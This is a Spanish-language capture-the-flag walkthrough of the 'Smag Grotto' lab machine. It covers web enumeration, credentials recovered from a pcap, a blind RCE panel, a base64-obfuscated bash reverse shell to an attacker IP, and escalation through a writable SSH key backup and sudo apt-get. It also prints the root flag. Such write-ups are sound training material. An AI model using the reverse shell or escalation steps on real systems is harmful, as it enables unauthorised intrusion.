# Smag Grotto


## Resumen

Es una máquina de dificultad fácil en la que se trabaja la enumeración de subdirectorios y la escalada de privilegios.

## Enumeración

Empiezo con un ping para saber el sistema operativo mediante el TTL.

`ping -c 1 <vmip>`

`64 bytes from <vmip>: icmp_seq=1 ttl=62 time=30.7 ms`

Con esto sé que la máquina es Linux.

Prosigo con nmap para escanear los puertos.

`nmap -sVC -p- --min-rate 5000 <vmip> -oG nmap`

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 74:e0:e1:b4:05:85:6a:15:68:7e:16:da:f2:c7:6b:ee (RSA)
|   256 bd:43:62:b9:a1:86:51:36:f8:c7:df:f9:0f:63:8f:a3 (ECDSA)
|_  256 f9:e7:da:07:8f:10:af:97:0b:32:87:c9:32:d7:1b:76 (ED25519)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Smag
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Puertos encontrados: `Apache/80` y `ssh/22`.

Como todavía no tengo credenciales, empiezo por el puerto 80.

## Análisis del puerto 80

Empiezo entrando a la web para ver qué contiene.

`curl <vmip>`

```html
<!DOCTYPE html>
<html>
    <head>
        <title>Smag</title>
        <link type="text/css" rel="stylesheet" href="materialize.min.css" media="screen,projection" />
    </head>

    <body class="container center-align">
        <h1>Welcome to Smag!</h1>
        <p>This site is still heavily under development, check back soon to see some of the awesome services we offer!</p>
    </body>
</html>
```

Por ahora no veo nada interesante, así que sigo enumerando subdirectorios con gobuster.

`gobuster dir -u http://<vmip> -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt`

```
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://<vmip>
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
mail                 (Status: 301) [Size: 313] [--> http://<vmip>/mail/]
```

Veo un subdirectorio interesante llamado `/mail`, así que entro para investigarlo.

![Contenido de /mail](Imagenes/mail.png)

Veo que hay un archivo de Wireshark (`dHJhY2Uy.pcap`) y arriba una nota que indica que los adjuntos solo se pueden descargar con `wget`. El enlace del adjunto es relativo, así que reviso el código fuente de la página para ver en qué directorio se encuentra el archivo y poder construir la ruta completa.

`wget http://<vmip>/aW1wb3J0YW50/dHJhY2Uy.pcap`

Una vez descargado, empiezo a investigarlo.

## Análisis del archivo pcap

Al abrir uno de los paquetes enviados me encuentro un POST hacia `/login.php` en el que se envían unas credenciales.

![Credenciales en el POST](Imagenes/credenciales.png)

![POST a /login.php](Imagenes/login.png)

También encuentro que el POST se hizo a un subdominio, ya que la cabecera `Host` indica `development.smag.thm`.

<!-- TODO: sustituir por una captura que muestre la cabecera Host: development.smag.thm -->

Así que lo añado a mi `/etc/hosts` para poder acceder a él.

`<vmip> development.smag.thm`

## Acceso inicial

Ahora, al entrar a `http://development.smag.thm/login.php`, veo el panel de login con el que puedo iniciar sesión con las credenciales encontradas antes.

Una vez iniciada la sesión veo que tengo un panel con el que puedo ejecutar comandos, pero es un RCE `blind`, ya que al poner los comandos no devuelven output. Así que conseguiré acceso mediante una revshell.

Pongo el listener:

`nc -lvnp 4444`

Mando el payload:

`echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTIuMTY4LjE0Ni4zOC80NDQ0IDA+JjE= | base64 -d | bash`

### Estabilizo la shell

```bash
script /dev/null -c bash
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
export SHELL=bash
```

## Escalada de privilegios a jake

Empiezo con `sudo -l`.

```
sudo -l
[sudo] password for www-data: 
```

A falta de contraseña sigo con los binarios SUID.

`find / -perm -4000 2>/dev/null`

```
/bin/umount
/bin/su
/bin/mount
/bin/ping6
/bin/ping
/bin/fusermount
/usr/bin/newgrp
/usr/bin/passwd
/usr/bin/chsh
/usr/bin/gpasswd
/usr/bin/sudo
/usr/bin/chfn
/usr/bin/vmware-user-suid-wrapper
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
/usr/lib/eject/dmcrypt-get-device
```

Tampoco hay nada interesante, así que sigo con crontab.

`cat /etc/crontab`

```
# m h dom mon dow user  command
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
*  *    * * *   root    /bin/cat /opt/.backups/jake_id_rsa.pub.backup > /home/jake/.ssh/authorized_keys
```

Aquí hay algo interesante: root copia cada minuto la backup de la clave pública de jake en su `authorized_keys`.

```bash
ls -l /opt/.backups/jake_id_rsa.pub.backup
-rw-rw-rw- 1 root root 563 Jun  5  2020 /opt/.backups/jake_id_rsa.pub.backup
```

Viendo que puedo escribir en este archivo, puedo poner mi clave pública para acceder como jake.

`echo "clave publica" > /opt/.backups/jake_id_rsa.pub.backup`

Espero un poco y accedo como `jake`.

`ssh -i <clave> jake@<vmip>`

Ahora puedo leer `user.txt`.

```
jake@smag:~$ cat user.txt
iusGorV7EbmxM5AuIe2w499ms****
```

## Escalada de privilegios a root

Vuelvo a empezar con `sudo -l`.

```
User jake may run the following commands on smag:
    (ALL : ALL) NOPASSWD: /usr/bin/apt-get
```

Veo que puedo ejecutar `/usr/bin/apt-get` como cualquier usuario sin contraseña.

Busco una manera de explotarlo en `https://gtfobins.org/`.

Comando usado:

`sudo -u root apt-get update -o APT::Update::Pre-Invoke::=/bin/sh`

![Shell como root](Imagenes/root.png)

Ahora, como root, puedo leer la flag que se encuentra en `/root`.

```
# cat root.txt
uJr6zRgetaniyHVRqqL58uRasybBKz2T
```

## Flujo de ataque

1. **Enumeración:** Se encuentran estos puertos mediante nmap: `22/ssh` y `Apache/80`.
2. **Análisis del puerto 80:** Se encuentra con gobuster el subdirectorio `mail` con un archivo `.pcap` que se descarga con `wget`. En el archivo se encuentran unas credenciales y un subdominio donde se pueden introducir, consiguiendo un panel con blind RCE.
3. **Acceso inicial:** Se consigue el acceso como `www-data` mediante una revshell.
4. **Escalada a jake:** Un crontab de root copia cada minuto una backup de la clave pública en el `authorized_keys` de `jake`. Como el archivo es escribible, se pone la clave pública propia para acceder por ssh sin contraseña.
5. **Escalada a root:** Con `sudo -l` se ve que `jake` puede ejecutar `/usr/bin/apt-get` como cualquier usuario sin contraseña. Se explota con GTFOBins, consiguiendo acceso como root y dando por terminada la máquina.
